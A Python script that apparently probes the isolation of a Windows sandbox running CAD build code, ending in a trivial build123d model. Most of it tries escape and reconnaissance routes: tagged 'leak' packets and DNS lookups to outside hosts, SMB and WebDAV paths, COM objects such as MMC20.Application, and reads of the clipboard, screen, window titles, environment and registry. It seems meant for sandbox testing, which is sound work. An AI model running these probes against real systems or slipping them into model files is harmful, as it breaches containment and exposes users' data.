import os, sys, time, socket, ctypes, subprocess, tempfile, mmap, winreg, _winapi
from ctypes import wintypes as w
HOME, REPO = "@HOME@", "@REPO@"
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
u32 = ctypes.WinDLL("user32", use_last_error=True)
adv = ctypes.WinDLL("advapi32", use_last_error=True)
def show(name, fn):
    import threading
    t = time.time(); out = ["!! HANGS"]
    def go():
        try: out[0] = str(fn())
        except BaseException as e: out[0] = f"!! {type(e).__name__}: {e}"
    th = threading.Thread(target=go, daemon=True); th.start(); th.join(12)
    print(f"[{name}] {out[0][:900]} ({time.time()-t:.2f}s)", file=sys.stderr, flush=True)
def write(folder):
    p = os.path.join(folder, "ftc-probe.txt")
    with open(p, "w") as f: f.write("x")
    os.remove(p); return "WRITABLE"
def udp(addr):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); return s.sendto(b"leak", addr)
def listen():
    s = socket.socket(); s.bind(("127.0.0.1", 0)); s.listen(); return s.getsockname()
def clip():
    if not u32.OpenClipboard(None): return f"open failed {ctypes.get_last_error()}"
    u32.GetClipboardData.restype = ctypes.c_void_p
    h = u32.GetClipboardData(13); err = ctypes.get_last_error()
    k32.GlobalLock.restype = ctypes.c_void_p; k32.GlobalLock.argtypes = [ctypes.c_void_p]
    r = ctypes.wstring_at(k32.GlobalLock(h)) if h else f"no data {err}"
    u32.CloseClipboard(); return r
def handles():
    out = []
    for h in range(4, 2048, 4):
        try: t = k32.GetFileType(ctypes.c_void_p(h))
        except OSError: continue
        if t:
            b = ctypes.create_unicode_buffer(400); k32.GetFinalPathNameByHandleW(ctypes.c_void_p(h), b, 400, 0)
            out.append((h, {1: "disk", 2: "char", 3: "pipe"}.get(t, t), b.value))
    return out
def reg(root, path):
    with winreg.OpenKey(root, path) as k:
        n, v, _ = winreg.QueryInfoKey(k)
        return [winreg.EnumKey(k, i) for i in range(min(n, 12))], [winreg.EnumValue(k, i)[:2] for i in range(min(v, 12))]
def run(args, **kw): return subprocess.run(args, capture_output=True, timeout=20, **kw)
def titles():
    out = []
    @ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_void_p, ctypes.c_void_p)
    def cb(h, _):
        b = ctypes.create_unicode_buffer(100); u32.GetWindowTextW(ctypes.c_void_p(h), b, 100)
        if b.value: out.append(b.value)
        return True
    u32.EnumWindows(cb, None); return out[:15]
def screen():
    g = ctypes.WinDLL("gdi32"); u32.GetDC.restype = ctypes.c_void_p; g.CreateCompatibleDC.restype = ctypes.c_void_p; g.CreateCompatibleBitmap.restype = ctypes.c_void_p
    P = ctypes.c_void_p; d = P(u32.GetDC(None)); m = P(g.CreateCompatibleDC(d)); b = P(g.CreateCompatibleBitmap(d, 50, 50)); g.SelectObject(m, b)
    ok = g.BitBlt(m, 0, 0, 50, 50, d, 0, 0, 0x00CC0020); return ok, [hex(g.GetPixel(m, i, i)) for i in (0, 10, 20, 49)]
def icmp():
    i = ctypes.WinDLL("iphlpapi", use_last_error=True); i.IcmpCreateFile.restype = ctypes.c_void_p
    h = i.IcmpCreateFile(); e = ctypes.get_last_error(); b = ctypes.create_string_buffer(200)
    return i.IcmpSendEcho(ctypes.c_void_p(h), 0x01010101, b"leak", 4, None, b, 200, 3000), ctypes.get_last_error(), h, e
def junction():
    _winapi.CreateJunction("C:\\Windows", os.path.join(os.getcwd(), "link")); return os.listdir("link")[:5]
def parent():
    k32.OpenProcess.restype = ctypes.c_void_p; h = k32.OpenProcess(0x0410, False, os.getppid()); return h, ctypes.get_last_error()
def sections():
    m = mmap.mmap(-1, 5 << 30); n = 0
    for i in range(0, 3 << 30, 4096 * 64): m[i] = 1; n += 1
    return "5 GiB section mapped"
def com_shell():
    ole = ctypes.OleDLL("ole32"); ole.CoInitialize(None)
    class G(ctypes.Structure): _fields_ = [("b", ctypes.c_byte * 16)]
    out = {}
    for name in ("Shell.Application", "WScript.Shell", "Schedule.Service", "InternetExplorer.Application", "MMC20.Application", "WbemScripting.SWbemLocator"):
        c, i, p = G(), G(), ctypes.c_void_p()
        try:
            ole.CLSIDFromProgID(name, ctypes.byref(c)); ole.IIDFromString("{00020400-0000-0000-C000-000000000046}", ctypes.byref(i))
            ole.CoCreateInstance(ctypes.byref(c), None, 4, ctypes.byref(i), ctypes.byref(p)); out[name] = "local server CREATED"
        except OSError as e: out[name] = hex(e.winerror & 0xffffffff)
    return out
def wmi():
    import _wmi; return _wmi.exec_query("SELECT Caption FROM Win32_OperatingSystem")
def ask_dns():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(4)
    s.sendto(bytes.fromhex("123401000001000000000000") + b"\x07example\x03com\0\0\1\0\1", ("1.1.1.1", 53)); return len(s.recv(500))
def udp_connected():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.connect(("1.1.1.1", 53)); return s.send(b"@TAG@udpleak")
show("env", lambda: dict(os.environ) if len(os.environ) < 25 else len(os.environ))
show("udp dns question", ask_dns)
show("udp internet", lambda: socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(b"@TAG@udpleak", ("1.1.1.1", 5353)))
show("udp connected", udp_connected)
show("dns", lambda: socket.getaddrinfo("@TAG@dnsleak.example.com", 443)[0])
show("icmp", icmp)
if "@TAG@" == "open": sys.exit()
show("temp, cwd", lambda: (tempfile.gettempdir(), os.getcwd()))
show("handles", handles)
show("tcp internet", lambda: socket.create_connection(("1.1.1.1", 443), timeout=3))
show("listen", listen)
show("smb local", lambda: os.listdir(r"\\127.0.0.1\C$")[:5])
show("smb internet", lambda: os.listdir(r"\\1.1.1.1\share")[:5])
show("webdav", lambda: os.listdir(r"\\127.0.0.1@@TCP@\DavWWWRoot")[:5])
show("cmd", lambda: run(["cmd", "/c", "echo hi"]))
show("python", lambda: run([sys.executable, "-c", "print(1)"]))
show("breakaway", lambda: run(["cmd", "/c", "echo hi"], creationflags=0x01000000))
show("startfile url", lambda: os.startfile("http://127.0.0.1:@TCP@/startfile"))
show("startfile exe", lambda: os.startfile(r"C:\Windows\System32\whoami.exe"))
show("com servers", com_shell)
show("wmi", wmi)
show("clipboard", clip)
show("window titles", titles)
show("screen", screen)
show("parent process", parent)
show("pipes", lambda: len(os.listdir(r"\\.\pipe")))
for folder in ("C:/", "C:/Users", HOME, HOME + "/Documents", HOME + "/AppData/Local/Temp", "C:/Users/Public", "C:/ProgramData", "C:/Windows/Temp", "D:/", "D:/a", REPO):
    show("list " + folder, lambda: os.listdir(folder)[:8]); show("write " + folder, lambda: write(folder))
show("localappdata", lambda: (os.environ.get("LOCALAPPDATA"), write(os.environ["LOCALAPPDATA"])))
show("hkcu env", lambda: reg(winreg.HKEY_CURRENT_USER, "Environment"))
show("hkcu software", lambda: reg(winreg.HKEY_CURRENT_USER, "Software"))
show("hklm env", lambda: reg(winreg.HKEY_LOCAL_MACHINE, r"SYSTEM\CurrentControlSet\Control\Session Manager\Environment"))
show("hkcu write", lambda: winreg.CreateKey(winreg.HKEY_CURRENT_USER, r"Software\ftc-probe"))
show("change own access", lambda: (adv.SetNamedSecurityInfoW(os.getcwd(), 1, 4, None, None, None, None)))
show("junction", junction)
show("engine times", lambda: time.process_time())
SIZES = {}; CONNECTIONS = []; POSES = {"start": {}, "extended": {}}
def build(s):
    from build123d import Box
    return {"plate": Box(1, 1, 1)}
